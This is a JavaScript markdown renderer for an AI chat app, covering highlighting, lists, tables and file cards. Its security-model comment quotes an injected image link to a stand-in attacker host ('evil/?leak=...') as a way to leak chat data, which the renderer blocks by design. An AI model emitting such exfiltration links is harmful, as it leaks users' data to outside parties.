/**
 * ==========================================================
 * Lotus AI - Markdown Renderer
 * ==========================================================
 * Small, dependency-free renderer for chat answers. Covers what
 * models actually produce: headings, bold/italic/strike, inline
 * code, fenced code blocks (with light syntax highlighting),
 * bullet / numbered / nested lists, block quotes, tables,
 * horizontal rules, links, bare URLs and trusted images.
 *
 * SECURITY MODEL
 * Input is HTML-escaped FIRST (including quotes), then a fixed
 * set of markdown constructs is turned into HTML. Raw HTML from a
 * model response / attached file / web page therefore can never
 * execute, and URLs can never break out of an attribute.
 * Image tags are only produced for trusted hosts — anything else
 * becomes a plain link — so injected "![](https://evil/?leak=...)"
 * can't fire a silent tracking request when a message renders.
 * The one exception that needs no host: a base64 data:image/jpeg|png|webp
 * address (a picture stored in the chat itself) — it cannot reach anywhere.
 * ==========================================================
 */

import { escapeHtml, icon } from "./utils.js";
import { copyText } from "./clipboard.js";
import { describeFile, formatSize, isWorthDownloading, isPreviewable, hashText } from "./fileDelivery.js";
import { describeScenes } from "./video/sceneModel.js";
import { bindFileCards } from "./fileCards.js";
import { isRunnableLang, isRunnableName } from "./sandbox/kinds.js";

const TRUSTED_IMAGE_HOSTS = ["image.pollinations.ai"];

function esc(text) {

    return escapeHtml(text).replace(/"/g, "&quot;").replace(/'/g, "&#39;");
}

function isTrustedImageUrl(url) {

    try {

        return TRUSTED_IMAGE_HOSTS.includes(new URL(url.replace(/&amp;/g, "&")).hostname);

    } catch {

        return false;
    }
}

// ----------------------------------------------------------
// SYNTAX HIGHLIGHTING (deliberately tiny, language-agnostic)
// ----------------------------------------------------------

const KEYWORDS = new Set((
    "break case catch class const continue default delete do else export extends finally for function if " +
    "import in instanceof let new of return static super switch this throw try typeof var void while with yield " +
    "async await def elif lambda pass from as is not and or global nonlocal raise assert del except print " +
    "public private protected final package interface enum struct fn mut impl pub match go func chan " +
    "select defer namespace using int float double long short char string bool boolean byte unsigned"
).split(/\s+/));

const SQL_KEYWORDS = new Set((
    "select insert update delete create table where join left right inner outer on group order by limit values " +
    "set into alter drop from as and or not null primary key foreign references index distinct having union " +
    "case when then else end like in is exists between asc desc count sum avg min max"
).split(/\s+/));

const SHELL_KEYWORDS = new Set((
    "if then else elif fi for while do done case esac function echo export local source cd return in"
).split(/\s+/));

const LITERALS = new Set(["true", "false", "null", "undefined", "None", "True", "False", "nil", "NaN", "Infinity", "TRUE", "FALSE", "NULL"]);

const PLAIN_LANGS = new Set(["", "text", "txt", "plain", "plaintext", "output", "log", "console", "diff", "markdown", "md"]);

const HASH_COMMENT_LANGS = new Set([
    "python", "py", "bash", "sh", "shell", "zsh", "yaml", "yml", "toml", "ruby", "rb", "r",
    "dockerfile", "makefile", "ini", "conf", "perl", "powershell", "ps1", "properties"
]);

const COMMENT_SOURCES = {
    hash: "#[^\\n]*",
    css: "\\/\\*[\\s\\S]*?\\*\\/",
    sql: "--[^\\n]*|\\/\\*[\\s\\S]*?\\*\\/",
    c: "\\/\\/[^\\n]*|\\/\\*[\\s\\S]*?\\*\\/"
};

const tokenRegexCache = {};

function getTokenRegex(style) {

    if (!tokenRegexCache[style]) {

        const strings =
            "\"\"\"[\\s\\S]*?\"\"\"|'''[\\s\\S]*?'''|" +
            "\"(?:\\\\.|[^\"\\\\\\n])*\"|'(?:\\\\.|[^'\\\\\\n])*'|`(?:\\\\.|[^`\\\\])*`";

        const numbers = "\\b0x[0-9a-fA-F]+\\b|\\b\\d[\\d_]*(?:\\.\\d+)?(?:[eE][+-]?\\d+)?\\b";

        const identifiers = "([A-Za-z_$][\\w$]*)(\\s*\\()?";

        tokenRegexCache[style] = new RegExp(
            `(${COMMENT_SOURCES[style]})|(${strings})|(${numbers})|${identifiers}`,
            "g"
        );
    }

    return tokenRegexCache[style];
}

function span(cls, text) {

    return `<span class="tok-${cls}">${esc(text)}</span>`;
}

function highlightMarkup(code) {

    const pattern = /(<!--[\s\S]*?-->)|(<\/?)([A-Za-z][\w:-]*)((?:\s+[^\s=>/]+(?:\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+))?)*)(\s*\/?>)|([^<]+|<)/g;

    let html = "";
    let match;

    while ((match = pattern.exec(code))) {

        if (match[1]) {

            html += span("c", match[1]);

        } else if (match[3]) {

            html += span("p", match[2]) + span("k", match[3]);

            html += match[4].replace(/(\s+)([^\s=>/]+)(\s*=\s*)?("[^"]*"|'[^']*'|[^\s>]+)?/g, (all, space, name, eq, value) =>
                esc(space) + span("f", name) + (eq ? span("p", eq) : "") + (value ? span("s", value) : "")
            );

            html += span("p", match[5]);

        } else {

            html += esc(match[6]);
        }
    }

    return html;
}

function isKeyword(word, language, style) {

    if (style === "sql") return SQL_KEYWORDS.has(word.toLowerCase());

    if (["bash", "sh", "shell", "zsh"].includes(language)) return SHELL_KEYWORDS.has(word);

    return KEYWORDS.has(word);
}

export function highlightCode(code, lang = "") {

    const language = String(lang).toLowerCase().trim();

    if (PLAIN_LANGS.has(language)) return esc(code);

    if (["html", "xml", "svg", "vue", "jsx", "tsx"].includes(language) && /^\s*</.test(code)) {

        return highlightMarkup(code);
    }

    let style = "c";

    if (HASH_COMMENT_LANGS.has(language)) style = "hash";
    else if (language === "css" || language === "scss" || language === "less") style = "css";
    else if (language === "sql") style = "sql";

    const regex = getTokenRegex(style);

    regex.lastIndex = 0;

    let html = "";
    let last = 0;
    let match;

    while ((match = regex.exec(code))) {

        html += esc(code.slice(last, match.index));

        last = match.index + match[0].length;

        const [whole, comment, string, number, identifier, paren] = match;

        if (comment) {

            html += span("c", comment);

        } else if (string) {

            const isKey = /^\s*:/.test(code.slice(last)) && !/^\s*::/.test(code.slice(last));

            html += span(isKey ? "key" : "s", string);

        } else if (number) {

            html += span("n", number);

        } else if (identifier) {

            if (isKeyword(identifier, language, style)) {

                html += span("k", identifier) + esc(paren || "");

            } else if (LITERALS.has(identifier)) {

                html += span("n", identifier) + esc(paren || "");

            } else if (paren) {

                html += span("f", identifier) + esc(paren);

            } else if (/^[A-Z][a-z]/.test(identifier)) {

                html += span("t", identifier);

            } else {

                html += esc(identifier);
            }

        } else {

            html += esc(whole);
        }
    }

    html += esc(code.slice(last));

    return html;
}

// ----------------------------------------------------------
// INLINE
// ----------------------------------------------------------

const URL_CHARS = "[^\\s<>\"')\\]]*[^\\s<>\"')\\].,;:!?]";

export function renderInline(text) {

    const stash = [];

    const hold = html => {

        stash.push(html);

        return `\u0001${stash.length - 1}\u0001`;
    };

    const codes = [];

    let out = text.replace(/`([^`\n]+)`/g, (_, code) => {

        codes.push(code);

        return `\u0002${codes.length - 1}\u0002`;
    });

    // pictures kept inside the chat (made by Gemini, js/imageGen.js): only real base64 image data
    out = out.replace(/!\[([^\]]*)\]\((data:image\/(?:jpeg|png|webp);base64,[A-Za-z0-9+/=]+)\)/g, (match, alt, url) =>
        hold(`<img src="${url}" alt="${alt}" decoding="async" class="message-image">`)
    );

    // images — only trusted hosts render as <img>
    out = out.replace(/!\[([^\]]*)\]\((https?:\/\/[^\s)]+)\)/g, (match, alt, url) =>
        hold(
            isTrustedImageUrl(url)
                ? `<img src="${url}" alt="${alt}" loading="lazy" decoding="async" class="message-image">`
                : `<a href="${url}" target="_blank" rel="noopener noreferrer">${alt || url}</a>`
        )
    );

    // [text](url) — the text may hold one level of brackets: a numbered source link "[[1]](url)" shows as "[1]"
    out = out.replace(/\[((?:[^\[\]]|\[[^\[\]]*\])+)\]\((https?:\/\/[^\s)]+)\)/g, (match, label, url) =>
        hold(`<a href="${url}" target="_blank" rel="noopener noreferrer">${renderInline(label)}</a>`)
    );

    // bare URLs
    out = out.replace(new RegExp(`(^|[\\s(>])(https?:\\/\\/${URL_CHARS})`, "g"), (match, lead, url) =>
        lead + hold(`<a href="${url}" target="_blank" rel="noopener noreferrer">${url}</a>`)
    );

    out = out
        .replace(/\*\*(?=\S)(.+?)(?<=\S)\*\*/g, "<strong>$1</strong>")
        .replace(/(?<![\w])__(?=\S)(.+?)(?<=\S)__(?![\w])/g, "<strong>$1</strong>")
        .replace(/(?<!\*)\*(?![\s*])(.+?)(?<![\s*])\*(?!\*)/g, "<em>$1</em>")
        .replace(/(?<![\w])_(?![\s_])(.+?)(?<![\s_])_(?![\w])/g, "<em>$1</em>")
        .replace(/~~(?=\S)(.+?)(?<=\S)~~/g, "<del>$1</del>");

    // restore (stash entries may themselves hold code placeholders)
    out = out.replace(/\u0001(\d+)\u0001/g, (_, i) => stash[Number(i)]);

    out = out.replace(/\u0002(\d+)\u0002/g, (_, i) => `<code>${codes[Number(i)]}</code>`);

    return out;
}

// ----------------------------------------------------------
// BLOCKS
// ----------------------------------------------------------

const LIST_ITEM = /^(\s*)([-*+•]|\d{1,3}[.)])\s+(.*)$/;
const HEADING = /^\s{0,3}(#{1,4})\s+(.+?)\s*#*\s*$/;
const HR = /^\s{0,3}([-*_])(?:\s*\1){2,}\s*$/;
const QUOTE = /^\s{0,3}&gt;\s?/;
const TABLE_SEPARATOR = /^\s*\|?\s*:?-+:?\s*(\|\s*:?-+:?\s*)*\|?\s*$/;

function splitRow(line) {

    let row = line.trim();

    if (row.startsWith("|")) row = row.slice(1);
    if (row.endsWith("|")) row = row.slice(0, -1);

    return row.split("|").map(cell => cell.trim());
}

function isTableStart(lines, index) {

    return (
        lines[index].includes("|") &&
        index + 1 < lines.length &&
        lines[index + 1].includes("-") &&
        TABLE_SEPARATOR.test(lines[index + 1]) &&
        splitRow(lines[index]).length === splitRow(lines[index + 1]).length
    );
}

function isBlockStart(lines, index) {

    const line = lines[index];

    return (
        HEADING.test(line) ||
        HR.test(line) ||
        QUOTE.test(line) ||
        LIST_ITEM.test(line) ||
        isTableStart(lines, index)
    );
}

function buildList(items) {

    let position = 0;

    function build(baseIndent) {

        const first = items[position];

        const tag = first.ordered ? "ol" : "ul";

        const startAttr = first.ordered && first.number !== 1 ? ` start="${first.number}"` : "";

        let html = `<${tag}${startAttr}>`;

        while (position < items.length && items[position].indent >= baseIndent) {

            const item = items[position];

            position++;

            let inner = renderInline(item.text).replace(/\n/g, "<br>");

            if (position < items.length && items[position].indent > item.indent) {

                inner += build(items[position].indent);
            }

            html += `<li>${inner}</li>`;
        }

        return `${html}</${tag}>`;
    }

    return build(items[0].indent);
}

function renderBlocks(escapedText) {

    const lines = escapedText.replace(/\r\n?/g, "\n").split("\n");

    const out = [];

    let i = 0;

    while (i < lines.length) {

        const line = lines[i];

        if (!line.trim()) {

            i++;

            continue;
        }

        let match = line.match(HEADING);

        if (match) {

            const level = match[1].length;

            out.push(`<h${level}>${renderInline(match[2])}</h${level}>`);

            i++;

            continue;
        }

        if (HR.test(line)) {

            out.push("<hr>");

            i++;

            continue;
        }

        if (QUOTE.test(line)) {

            const quoted = [];

            while (i < lines.length && QUOTE.test(lines[i])) {

                quoted.push(lines[i].replace(QUOTE, ""));

                i++;
            }

            out.push(`<blockquote>${renderBlocks(quoted.join("\n"))}</blockquote>`);

            continue;
        }

        if (isTableStart(lines, i)) {

            const header = splitRow(lines[i]);

            const aligns = splitRow(lines[i + 1]).map(cell => {

                const left = cell.startsWith(":");
                const right = cell.endsWith(":");

                return left && right ? "center" : right ? "right" : left ? "left" : "";
            });

            i += 2;

            const rows = [];

            while (i < lines.length && lines[i].trim() && lines[i].includes("|")) {

                rows.push(splitRow(lines[i]));

                i++;
            }

            const cell = (tag, text, index) =>
                `<${tag}${aligns[index] ? ` style="text-align:${aligns[index]}"` : ""}>${renderInline(text ?? "")}</${tag}>`;

            out.push(
                `<div class="table-wrap"><table><thead><tr>${header.map((text, index) => cell("th", text, index)).join("")}</tr></thead>` +
                `<tbody>${rows.map(row => `<tr>${header.map((_, index) => cell("td", row[index], index)).join("")}</tr>`).join("")}</tbody></table></div>`
            );

            continue;
        }

        if (LIST_ITEM.test(line)) {

            const items = [];

            while (i < lines.length) {

                const itemMatch = lines[i].match(LIST_ITEM);

                if (itemMatch) {

                    items.push({
                        indent: itemMatch[1].replace(/\t/g, "    ").length,
                        ordered: /\d/.test(itemMatch[2]),
                        number: parseInt(itemMatch[2], 10),
                        text: itemMatch[3]
                    });

                    i++;

                } else if (items.length && lines[i].trim() && /^\s{2,}\S/.test(lines[i]) && !isBlockStart(lines, i)) {

                    items[items.length - 1].text += "\n" + lines[i].trim();

                    i++;

                } else {

                    break;
                }
            }

            out.push(buildList(items));

            continue;
        }

        // paragraph — gathers soft-wrapped lines until the next block
        const paragraph = [];

        while (i < lines.length && lines[i].trim() && (paragraph.length === 0 || !isBlockStart(lines, i))) {

            paragraph.push(lines[i]);

            i++;
        }

        out.push(`<p>${renderInline(paragraph.join("\n")).replace(/\n/g, "<br>")}</p>`);
    }

    return out.join("");
}

// ----------------------------------------------------------
// PUBLIC
// ----------------------------------------------------------

/** Code longer than this is shown without colouring (colouring a whole app per keystroke of the stream is slow). */
const HIGHLIGHT_LIMIT = 40_000;

const highlighted = (code, lang) => code.length > HIGHLIGHT_LIMIT ? esc(code) : highlightCode(code, lang);

/**
 * A code block the model gave a file name (```html file="index.html"): a card with
 * Download / Preview / Copy, the code folded away. While the block is still being
 * written there are no buttons yet, only the name and a live count.
 */
/** What a document card says before the file is built (the real pages / size replace it a moment later). */
function documentSub(file) {

    const text = file.code.trim();

    if (file.document === "xlsx") return `${Math.max(0, countRows(text))} satır`;

    return `${text ? text.split(/\s+/).length : 0} kelime`;
}

const countRows = text => (text ? text.split("\n").filter(line => line.trim() && !/^[\s|:+-]+$/.test(line)).length : 0);

const DOCUMENT_ICONS = { pdf: "file", docx: "file", xlsx: "sheet", pptx: "slides" };

/** A video script is not downloaded: the card builds the video ("Videoyu oluştur" opens the studio). */
function renderVideoCard(file, writing) {

    const scenes = describeScenes(file.code);

    const sub = writing
        ? `Senaryo yazılıyor…${scenes ? ` ${esc(scenes)}` : ""}`
        : [file.label, scenes].filter(Boolean).map(esc).join(" · ");

    const actions = writing ? "" : `
        <div class="file-card-actions">
            <button class="file-card-button primary" type="button" data-file-action="video">${icon("video")}<span>Videoyu oluştur</span></button>
            <button class="file-card-button" type="button" data-file-action="copy">${icon("copy")}<span>Kopyala</span></button>
        </div>`;

    const tail = writing
        ? `<pre class="file-card-tail" aria-hidden="true">${esc(file.code.split("\n").slice(-3).map(line => line.slice(0, 110)).join("\n"))}</pre>`
        : `<details class="file-card-code"><summary>Senaryoyu göster</summary><pre><code>${esc(file.code)}</code></pre></details>`;

    return `
        <div class="file-card" data-name="${esc(file.name)}" data-lang="${esc(file.lang)}" data-state="${writing ? "writing" : "ready"}" data-video="1">
            <div class="file-card-head">
                <span class="file-card-icon">${icon("video")}</span>
                <span class="file-card-meta">
                    <b class="file-card-name">${esc(file.name)}</b>
                    <span class="file-card-sub">${sub}</span>
                </span>
            </div>
            ${actions}
            ${tail}
        </div>
    `;
}

function renderFileCard(file, writing) {

    if (file.video) return renderVideoCard(file, writing);

    const isDocument = Boolean(file.document);

    const attributes = `data-name="${esc(file.name)}" data-lang="${esc(file.lang)}" data-state="${writing ? "writing" : "ready"}"`
        + (isDocument ? ` data-document="${esc(file.document)}" data-label="${esc(file.label)}" data-key="${esc(hashText(`${file.name}\u0000${file.code}`))}"` : "");

    const sub = writing
        ? `${isDocument ? "Hazırlanıyor" : "Yazılıyor"}… ${esc(formatSize(file.bytes))}`
        : isDocument
            ? [file.label, documentSub(file)].map(esc).join(" · ")
            : [file.label, formatSize(file.bytes), `${file.lines} satır`].map(esc).join(" · ");

    const actions = writing ? "" : `
        <div class="file-card-actions">
            <button class="file-card-button primary" type="button" data-file-action="download">${icon("download")}<span>İndir</span></button>
            ${file.previewable ? `<button class="file-card-button" type="button" data-file-action="preview">${icon("external")}<span>Önizle</span></button>` : ""}
            ${!isDocument && isRunnableName(file.name) ? `<button class="file-card-button" type="button" data-file-action="workshop" title="Kod Atölyesi'nde çalıştır, düzenle, hataları gör">${icon("play")}<span>Çalıştır</span></button>` : ""}
            <button class="file-card-button" type="button" data-file-action="copy">${icon("copy")}<span>Kopyala</span></button>
        </div>`;

    const tail = writing
        ? `<pre class="file-card-tail" aria-hidden="true">${esc(file.code.split("\n").slice(-3).map(line => line.slice(0, 110)).join("\n"))}</pre>`
        : `<details class="file-card-code"><summary>${isDocument ? "Kaynağı göster" : "Kodu göster"}</summary><pre><code>${highlighted(file.code, file.lang)}</code></pre></details>`;

    const symbol = isDocument ? (DOCUMENT_ICONS[file.document] || "file") : (file.previewable || file.lang === "html" ? "globe" : "file");

    return `
        <div class="file-card" ${attributes}>
            <div class="file-card-head">
                <span class="file-card-icon">${icon(symbol)}</span>
                <span class="file-card-meta">
                    <b class="file-card-name">${esc(file.name)}</b>
                    <span class="file-card-sub">${sub}</span>
                </span>
            </div>
            ${actions}
            ${tail}
        </div>
    `;
}

function renderCodeBlock(info, code, writing) {

    const file = describeFile(info, code);

    if (file.explicit) return renderFileCard(file, writing);

    const offer = !writing && isWorthDownloading(file.code, file.lang);

    // A page / style / script / drawing of some size can be run in the Kod Atölyesi (js/sandbox/workspace.js).
    const runLang = isRunnableLang(file.lang) ? file.lang : /<!doctype html|<html[\s>]/i.test(file.code) ? "html" : "";

    const trimmed = file.code.trim();

    const runnable = !writing && Boolean(runLang) && (trimmed.includes("\n") || trimmed.length >= 40);

    const buttons = (runnable ? '<button class="code-copy-button code-action-button" type="button" data-file-action="workshop" title="Kod Atölyesi\'nde çalıştır, düzenle, hataları gör">Çalıştır</button>' : "")
        + (offer
            ? `${isPreviewable(file.name) || /<!doctype html|<html[\s>]/i.test(file.code) ? '<button class="code-copy-button code-action-button" type="button" data-file-action="preview">Önizle</button>' : ""}
           <button class="code-copy-button code-action-button" type="button" data-file-action="download">İndir</button>`
            : "");

    return `
        <div class="code-block" ${offer || runnable ? `data-name="${esc(file.name)}" data-lang="${esc(runLang || file.lang)}"` : ""}>
            <div class="code-block-header">
                <span>${esc(info.trim().split(/\s+/)[0] || "kod")}</span>
                <div class="code-block-actions">
                    ${buttons}
                    <button class="code-copy-button" type="button">Kopyala</button>
                </div>
            </div>
            <pre><code>${highlighted(file.code, file.lang)}</code></pre>
        </div>
    `;
}

export function renderMarkdown(rawText) {

    const segments = String(rawText ?? "").split(/```/g);

    let html = "";

    segments.forEach((segment, index) => {

        if (index % 2 === 1) {

            const firstLineBreak = segment.indexOf("\n");

            const info = firstLineBreak === -1 ? segment : segment.slice(0, firstLineBreak);

            const code = (firstLineBreak === -1 ? "" : segment.slice(firstLineBreak + 1)).replace(/\n$/, "");

            // The last piece of a text with an odd number of fences is a block that is still being written.
            const writing = index === segments.length - 1 && segments.length % 2 === 0;

            // ```one line``` (closed on the same line) is code without a language.
            if (firstLineBreak === -1 && !writing) {

                html += renderCodeBlock("", info, false);

                return;
            }

            // The opening line is not finished yet ("html file=\"ind"): show it as a plain block until it is.
            if (firstLineBreak === -1) {

                html += `
                    <div class="code-block">
                        <div class="code-block-header">
                            <span>${esc(info.trim().split(/\s+/)[0] || "kod")}</span>
                            <div class="code-block-actions"><button class="code-copy-button" type="button">Kopyala</button></div>
                        </div>
                        <pre><code></code></pre>
                    </div>
                `;

                return;
            }

            html += renderCodeBlock(info, code, writing);

        } else if (segment.trim()) {

            html += renderBlocks(esc(segment));
        }
    });

    return html;
}

/**
 * Wires up "Kopyala" buttons rendered inside code blocks by
 * renderMarkdown(). Call once after inserting HTML into the DOM.
 */
export function bindCodeCopyButtons(container) {

    container.querySelectorAll(".code-copy-button").forEach(button => {

        if (button.dataset.bound) return;

        button.dataset.bound = "true";

        button.addEventListener("click", async () => {

            const code = button.closest(".code-block")?.querySelector("code")?.textContent ?? "";

            const ok = await copyText(code);

            const original = "Kopyala";

            button.textContent = ok ? "Kopyalandı" : "Kopyalanamadı";

            button.classList.toggle("copied", ok);

            setTimeout(() => {

                button.textContent = original;

                button.classList.remove("copied");

            }, 1600);
        });
    });

    // Download / preview / ZIP of file cards and long code blocks.
    bindFileCards(container);
}
